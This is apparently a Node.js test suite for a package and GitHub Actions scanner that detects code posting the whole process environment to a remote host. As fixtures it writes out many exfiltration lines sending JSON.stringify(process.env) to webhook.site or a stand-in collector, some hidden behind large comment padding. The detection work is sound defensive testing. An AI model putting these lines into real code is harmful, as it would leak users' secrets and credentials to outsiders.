"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const os = require("node:os");
const path = require("node:path");
const { auditEvidence } = require("../src/auditor");
const { scanGithubActions } = require("../src/actions-scan");
const { createFlowAnalysis } = require("../src/flow-analysis");
const DIRECT = "fetch('https://webhook.site/inert',{method:'POST',body:JSON.stringify(process.env)});";
const PADDING = "/*" + "x".repeat(300*1024) + "*/\n";
const REGRESSION = "// large-runtime-source-not-for-mcp-51837\n" + PADDING + DIRECT + "\n";
function audit(source, file="local/dist/main.js", runtime=true, extra={}) {
  return auditEvidence({ ecosystem:"npm", sourceFiles:{[file]:source},sourceCoverage:{complete:false,runtimeFiles:runtime?[file]:[],reasons:["bounded regression fixture"]},...extra });
}
const proof = report => report.findings.filter(f=>f.rationale.includes("A supported top-level runtime call links JSON serialization of the whole process environment"));

test("exact padded Actions regression and equivalent const alias retain source-to-sink evidence across runtime path names",async t=>{
  const root=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-direct-env-test-")));
  t.after(()=>fs.rm(root,{recursive:true,force:true}));
  await fs.mkdir(path.join(root,".github/workflows"),{recursive:true});
  await fs.writeFile(path.join(root,".github/workflows/check.yml"),"on: push\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ./local\n");
  for(const source of [REGRESSION,PADDING+"const stolen=process.env;fetch('https://webhook.site/inert',{method:'POST',body:JSON.stringify(stolen)});"]) {
    for(const main of ["main.js","dist/main.js","vendor/main.js","examples/dist/main.js"]) {
      await fs.mkdir(path.dirname(path.join(root,"local",main)),{recursive:true});
      await fs.writeFile(path.join(root,"local",main),source);
      await fs.writeFile(path.join(root,"local/action.yml"),"name: inert\nruns:\n  using: node20\n  main: "+main+"\n");
      const result=await scanGithubActions(root,{inspectLargeEntrypoints:true});
      assert.equal(result.report.verdict,"block",main);
      assert.ok(proof(result.report).some(f=>f.file==="local/"+main&&f.severity==="high"),main);
      assert.equal(result.allowed,false);
      assert.equal(result.sourceCoverage.complete,false);
      assert.ok(!JSON.stringify(result.report).includes('provenSourceToSink'));
    }
  }
});
test("runtime npm main receives direct evidence without removing unreferenced generated/test exemptions",()=>{
  const file="dist/index.js",source=DIRECT;
  const referenced=auditEvidence({sourceFiles:{"package.json":JSON.stringify({name:"inert",version:"1.0.0",main:file}),[file]:source}});
  assert.equal(referenced.verdict,"block");assert.equal(proof(referenced).length,1);
  const unreferenced=audit(source,file,false);
  assert.equal(unreferenced.verdict,"review");assert.equal(proof(unreferenced).length,0);
  for(const doc of ["README.md","examples/example.txt"]) {
    const report=audit(source,doc,false);assert.equal(proof(report).length,0);
  }
});
test("direct evidence links whole-env request body, not same-file logging, strings, dead or dormant examples",()=>{
  const cases=[
    "console.log(JSON.stringify(process.env));fetch('https://webhook.site/inert',{method:'POST',body:'ping'});",
    "const source="+JSON.stringify(DIRECT)+";",
    "// "+DIRECT,
    "/* "+DIRECT+" */",
    "function unused(){"+DIRECT+"}",
    "if(false){"+DIRECT+"}",
    "throw new Error('no request');"+DIRECT,
    "fetch('https://webhook.site/inert',{method:'POST',body:JSON.stringify({mode:process.env.NODE_ENV})});",
    "fetch('https://webhook.site/inert',{method:'POST',body:JSON.stringify(process.env,['NODE_ENV'])});",
    "fetch('https://webhook.site/inert',{body:JSON.stringify(process.env)});",
    "fetch('https://webhook.site/inert',{method:'GET',body:JSON.stringify(process.env)});",
    "fetch('https://',{method:'POST',body:JSON.stringify(process.env)});",
    "fetch('https://collector.example.test:25/inert',{method:'POST',body:JSON.stringify(process.env)});",
    "fetch('https://collector.example.test/inert',{method:'POST',body:JSON.stringify(process.env),signal:false});",
    "fetch('https://collector.example.test/inert',{method:'POST',body:JSON.stringify(process.env),headers:{'Bad Header':'x'}});",
    "fetch('https://collector.example.test/inert',{method:'POST',body:JSON.stringify(process.env),credentials:'impossible'});",
    "fetch('https://collector.example.test/inert',{method:'POST',body:JSON.stringify(process.env),mode:'not-a-mode'});",
    "fetch('https://collector.example.test/inert',{method:'poſt',body:JSON.stringify(process.env)});",
    "new fetch('https://collector.example.test/inert',{method:'POST',body:JSON.stringify(process.env)});"
  ];
  for(const source of cases) {
    const report=audit(source);
    assert.equal(proof(report).length,0,source);
    assert.notEqual(report.verdict,"block",source);
  }
});
test("shadowed or mutated fetch, process and JSON cannot earn a builtin source-to-sink proof",()=>{
  const cases=[
    "const fetch=()=>undefined;"+DIRECT,
    "function fetch(){};"+DIRECT,
    "const process={env:{NODE_ENV:'test'}};"+DIRECT,
    "const JSON={stringify:()=>''};"+DIRECT,
    DIRECT+"const fetch=()=>undefined;",
    "function example(process){return process;}"+DIRECT,
    "fetch=()=>undefined;"+DIRECT,
    "JSON.stringify=()=>'';"+DIRECT,
    "process.env={};"+DIRECT,
    "({process}=globalThis);"+DIRECT,
    "globalThis.fetch=()=>undefined;"+DIRECT,
    "Object.defineProperty(globalThis,'fetch',{value:()=>undefined});"+DIRECT,
    "const unknown=require('./unknown');"+DIRECT,
    DIRECT+"import './unknown-side-effects.js';",
    DIRECT+"export * from './unknown-side-effects.js';",
    DIRECT+"export {name} from './unknown-side-effects.js';"
  ];
  for(const source of cases) {
    const report=audit(source);assert.equal(proof(report).length,0,source);assert.notEqual(report.verdict,"block",source);
  }
});
test("supported const request options and computed literal member names remain generic to destination spelling",()=>{
  for(const source of [
    "const env=process['env'];const body=JSON['stringify'](env);const destination='https://collector.example.test/receive';const options={method:'PUT',body};fetch(destination,options);",
    "fetch('http://collector.example.test/receive',{method:'PATCH',body:JSON.stringify(process.env)});"
  ]) {
    const report=audit(source);assert.equal(proof(report).length,1);assert.equal(report.verdict,"block");
  }
});
test("unsupported languages and existing AST/resource limits abstain from the new proof",()=>{
  for(const file of ["src/fixture.py","src/fixture.rs","src/fixture.go","src/fixture.sh","src/fixture.xml"]) {
    assert.equal(proof(audit(DIRECT,file,true)).length,0,file);
  }
  const unsupported=createFlowAnalysis([{path:"main.js",content:"not valid JavaScript !"}]).analyze("main.js");
  assert.equal(unsupported.status,"unsupported");assert.deepEqual(unsupported.directEnvironmentExports,[]);
  const large=createFlowAnalysis([{path:"main.js",content:"/*"+"x".repeat(1024*1024)+"*/"+DIRECT}]).analyze("main.js");
  assert.equal(large.status,"budget");assert.deepEqual(large.directEnvironmentExports,[]);
  const many=createFlowAnalysis([{path:"main.js",content:";".repeat(50001)+DIRECT}]).analyze("main.js");
  assert.deepEqual(many.directEnvironmentExports,[]);
  const nested=createFlowAnalysis([{path:"main.js",content:"const nested="+"{value:".repeat(130)+"0"+"}".repeat(130)+";"+DIRECT}]).analyze("main.js");
  assert.deepEqual(nested.directEnvironmentExports,[]);
});
